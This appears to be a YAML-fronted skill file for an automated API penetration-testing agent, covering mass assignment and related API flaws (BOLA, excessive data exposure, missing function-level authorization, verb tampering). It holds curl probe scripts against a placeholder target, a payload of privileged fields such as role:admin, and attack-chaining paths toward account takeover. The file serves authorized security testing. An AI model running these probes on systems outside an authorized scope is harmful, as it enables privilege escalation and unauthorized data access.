---
skill_id: skill.family.mass_assignment
name: Mass Assignment (API)
version: 1.1.0
category: vulnerability_testing
family_id: mass_assignment
phase_ids:
- P13
- P16
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- api_probe
optional_tools:
- bl-test
- api-skill-top20
fallback_tools:
- bl-test
- api-skill-top20
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.api_security
aliases:
- mass assignment
- autobind
- over-posting
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica mass_assignment (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Mass Assignment (API) — API aceita campo extra privilegiado (ex.: role/isAdmin) ou resposta expõe campo privilegiado gravável.

Família canônica `mass_assignment` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.api_security`.

# When To Use

- Fase(s) primária(s): P16
- Fases relacionadas: P13, P16
- Gatilhos/aliases: mass assignment, autobind, over-posting

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `api_probe`

# Execution Strategy

1. comparar schema de resposta com campos aceitos no POST/PUT
2. campo privilegiado na resposta + gravável no contrato = possibilidade; mutação só autorizada

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| api_probe | detecção read-only de campo privilegiado | stage 1 |

# Payload Candidates

- `{"role":"admin"} (somente com allow_mutations)`
- `{"is_verified":true} (idem)`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: campo privilegiado persistido após mutação autorizada e revertida
- weak: campo privilegiado apenas exposto na resposta

Política de evidência: mass_assignment: sem allow_mutations = candidate (possibilidade), nunca confirmed

# Validation Logic

- **Sinal de confirmação**: API aceita campo extra privilegiado (ex.: role/isAdmin) ou resposta expõe campo privilegiado gravável.
- **Método seguro**: Sinalização read-only por campos privilegiados expostos; confirmação ativa exige autorização de mutação.
- **Ferramentas de confirmação**: `api_probe`, `api-skill-top20`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.mass_assignment": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "mass_assignment"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.api_security) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.api_security — API Security Risk Assessment

> Fonte: `skills/vulnerability_testing/api_security.md` (superseded_by skill.family.mass_assignment)

### Objective

Assess API security risk across broken object-level authorization (BOLA/IDOR), mass assignment (unintended property binding), excessive data exposure (API returns more data than the client needs), missing function-level authorization, and HTTP verb tampering. API vulnerabilities are the #1 class in HackerOne reports because APIs expose the full object model with weaker input validation than web UIs.

### When To Use

Use when reports mention:
- REST API endpoints (`/api/v1/users/`, `/api/v2/orders/`)
- Mobile API backends (often undocumented, less tested)
- Undocumented or internal endpoints found in JavaScript source
- Object access without ownership check (BOLA/IDOR)
- Extra fields sent to POST/PUT/PATCH accepted by server (mass assignment)
- API returning full user objects, internal IDs, hashes, or metadata not needed by the UI
- HTTP methods not expected to work (PUT on a GET-only endpoint)
- API version differences (`/v1/` vs `/v2/` — v1 might have weaker controls)
- GraphQL introspection (see graphql.md skill)

### Preconditions

- API endpoint is in scope.
- Required auth context is available or limitation is recorded.
- Test accounts with different roles available for auth comparison.
- Requests are read-only unless disposable test data exists.

### Offensive Reasoning

- O que essa descoberta pode permitir? Unauthorized access, excessive data, mass assignment to elevate privileges, or unsafe state changes.
- Isso pode gerar pivo? Yes, APIs expose object graphs and automation surfaces.
- Isso pode expor credenciais? API responses may expose tokens, keys, or sensitive internal fields.
- Isso pode aumentar superficie? Yes, APIs often reveal hidden business functions.
- Isso pode virar cadeia de risco? Yes, API issues chain with IDOR, auth bypass, and business logic.

Common HackerOne API patterns (TOPAPI):
- **Excessive data exposure**: `GET /api/user/me` returns 50 fields including `password_hash`, `api_key`, `internal_notes` when UI only shows 5.
- **Mass assignment**: `POST /api/user/profile` with `{"name": "test", "role": "admin"}` → server binds `role` field → privilege escalation.
- **Missing function-level auth**: `DELETE /api/admin/users/123` — no admin role check, any authenticated user can delete.
- **HTTP verb tampering**: `GET /api/settings` is public; `PUT /api/settings` changes settings without auth check.
- **API version regression**: `POST /api/v1/login` has no rate limiting; `v2` does.
- **Hidden endpoints in JS**: `fetch('/internal/api/debug')` found in minified JS → exposes dev endpoints.

### Execution Strategy

**HOW to discover hidden API endpoints from JavaScript:**
```bash
### Extract API paths from JS bundles
curl -s "https://target.com/app.js" | grep -oP '"/api/[^"]*"' | sort -u

### Or use a broader pattern
curl -s "https://target.com/" | grep -oP 'fetch\("[^"]*"\)' | head -20

### Check for Swagger/OpenAPI
curl -s -o /dev/null -w "%{http_code}" "https://target.com/api/openapi.json"
curl -s -o /dev/null -w "%{http_code}" "https://target.com/swagger-ui/"
```

**HOW to test for excessive data exposure:**
```bash
### Step 1: Make an authenticated API call and examine ALL returned fields
curl -s "https://target.com/api/v1/users/me" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  | python3 -m json.tool

### Step 2: Identify fields not needed by the UI (cross-reference with what's shown)
### HIGH RISK fields to look for:
### password_hash, password_reset_token, two_factor_secret, api_key, secret_token
### internal_id, admin_notes, role (if it shouldn't be client-visible)
### PII beyond what's needed: full_ssn, full_cc_number, dob

### Step 3: Compare with what the UI actually renders — extra server fields = exposure
```

**HOW to test for mass assignment:**
```bash
### Step 1: Identify what fields the API normally accepts
### Find the standard POST body from the UI/documentation
NORMAL_BODY='{"name": "Test User", "email": "test@example.com"}'

### Step 2: Add privileged fields the attacker SHOULD NOT be able to set
MASS_ASSIGN_BODY='{"name": "Test User", "email": "test@example.com", "role": "admin", "is_admin": true, "credits": 99999}'

curl -s -X PUT "https://target.com/api/v1/users/me" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -H "Content-Type: application/json" \
  -d "$MASS_ASSIGN_BODY" \
  | python3 -m json.tool

### Step 3: Verify if the injected fields were accepted — re-fetch the object
curl -s "https://target.com/api/v1/users/me" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  | python3 -m json.tool | grep -iE "role|admin|credits"
### If "role": "admin" appears: MASS ASSIGNMENT confirmed
```

**HOW to test for missing function-level authorization:**
```bash
### Test admin/privileged endpoints with a regular user token
ADMIN_TOKEN="eyJ...admin..."  # Token from an admin account
USER_TOKEN="eyJ...regular..."  # Token from a regular user account

### Try admin-level operations with user token
for endpoint in \
  "GET /api/admin/users" \
  "GET /api/admin/settings" \
  "DELETE /api/users/999" \
  "PUT /api/users/999/role" \
  "GET /api/v1/reports/all"; do
  
  METHOD=$(echo $endpoint | cut -d' ' -f1)
  PATH=$(echo $endpoint | cut -d' ' -f2)
  
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -X "$METHOD" "https://target.com$PATH" \
    -H "Authorization: Bearer $USER_TOKEN")
  echo "$METHOD $PATH → $STATUS"
  # 200/201 with user token on admin endpoint = MISSING AUTH
done
```

**HOW to test HTTP verb tampering:**
```bash
### If GET /api/settings is read-only, test if PUT/PATCH/DELETE work without auth
TARGET="https://target.com/api/v1/user/settings"

for method in GET POST PUT PATCH DELETE OPTIONS; do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -X "$method" "$TARGET" \
    -H "Authorization: Bearer USER_TOKEN" \
    -H "Content-Type: application/json" \
    -d '{"setting": "value"}')
  echo "$method $TARGET → $status"
done
### POST/PUT/PATCH returning 200 when they should return 405: verb tampering risk
```

**HOW to test API version regression:**
```bash
### Test if older API versions have weaker security
BASE_URL="https://target.com"
ENDPOINT="/api/FUZZ/admin/users"

for version in v1 v2 v3 v4 v5 v6 v7 v8 v9 v10 v11 v12; do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    "$BASE_URL/api/$version/admin/users" \
    -H "Authorization: Bearer USER_TOKEN")
  echo "v$version → $status"
  # A version that returns 200 when others return 403: version regression
done
```

**HOW to test for unauthenticated API access:**
```bash
### Remove Authorization header entirely
curl -s "https://target.com/api/v1/users" \
  -w "\nSTATUS: %{http_code}\n"

### Use an expired/invalid token
curl -s "https://target.com/api/v1/users" \
  -H "Authorization: Bearer INVALID_TOKEN_1337" \
  -w "\nSTATUS: %{http_code}\n"

### Expected: 401 Unauthorized
### If 200: auth is not enforced
```

### Tool Mapping

- curl: API request/response capture with auth comparison.
- curl-headers: auth, cache and CORS header context.
- ffuf: API endpoint discovery and parameter fuzzing.
- nuclei: optional passive API exposure templates.
- manual_http_probe: fallback for complex auth flows.

### Payload Candidates

Mass assignment fields to inject:
```json
{
  "role": "admin",
  "is_admin": true,
  "account_type": "premium",
  "credits": 99999,
  "subscription_tier": "enterprise",
  "verified": true,
  "is_staff": true
}
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP. Evidence must include endpoint context, auth state, baseline/control comparison and negative control.

### Expected Evidence

For each API test:

- `api_endpoint_context`: method, URL, auth mode, and data class.
- `authorization_or_input_control`: what access control should be enforced.
- `test_request`: exact request sent (with sensitive values redacted).
- `test_response`: response body and status code.
- `negative_control`: expected-to-fail request (e.g., same request with wrong token → 401).
- `risk_context`: sensitivity of data exposed or action performed.

**HOW to determine severity:**
- **Critical**: Mass assignment to `role: admin`; unauthenticated access to data-modification endpoints
- **High**: Excessive data with tokens/secrets/passwords; missing auth on admin functions
- **Medium**: Excessive data with PII (name, email, phone beyond needed); HTTP verb tampering allowing state changes
- **Low**: Excessive informational fields; API version with slightly weaker rate limiting

### Validation Logic

**HOW to validate — step by step:**

1. **Baseline**: make a normal authenticated request — confirm it works (200).
2. **Privilege test**: repeat with lower-privilege token or no token — should return 401/403.
3. **Mass assignment**: add extra privileged fields to a writable endpoint — re-fetch to confirm binding.
4. **Excessive data**: review ALL fields in response — document any fields not needed by the client UI.
5. **Verb tampering**: test PUT/DELETE on GET-only endpoints — confirm 405 is returned.
6. **Negative control**: invalid token → must return 401 to confirm endpoint requires auth.

Status decisions:
- `validated`: Reproducible server-side control failure confirmed — privileged action performed with insufficient auth, or mass-assigned field persisted.
- `partial`: Response is suspicious (unexpected fields, unexpected 200) but cannot confirm server-side effect without read-write test data.
- `inconclusive`: Only documentation-level finding; no response evidence to confirm the issue.
- `blocked`: Test data required for destructive operations; human review required.

### Retry Strategy

Retry with another role/object or safer input variant. Try X-HTTP-Method-Override for verb tampering bypass. Do not fuzz aggressively or mutate real user data.

### Chaining Opportunities

- Mass assignment → privilege escalation → admin function access.
- Excessive data exposure → token/key theft → ATO.
- Missing function-level auth → admin API abuse.
- API version regression → bypass rate limiting → brute force.
- Hidden internal endpoints → SSRF, debug, or admin functionality.

### False Positive Controls

- Compare roles/scopes: confirm regular user should NOT have access.
- Confirm response is not public data (many APIs have public reads).
- Avoid inferring vulnerability from status code alone — confirm response body content.
- For mass assignment: re-fetch the object after PUT/PATCH to confirm the field was actually bound.

### Post-Execution Updates

Update API memory, hypotheses, evidence strength and risk report.

#### Changelog

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Mass assignment curl technique with field injection and re-fetch verification, excessive data exposure field audit, missing function-level auth multi-endpoint test, HTTP verb tampering loop, API version regression enumeration, JS source hidden endpoint discovery from TOPAPI patterns.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: reddelexc-hackerone-toplists-2026-05-20
- Change type: initial_skill
- Added learning: TOPAPI reports require API-specific risk assessment.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
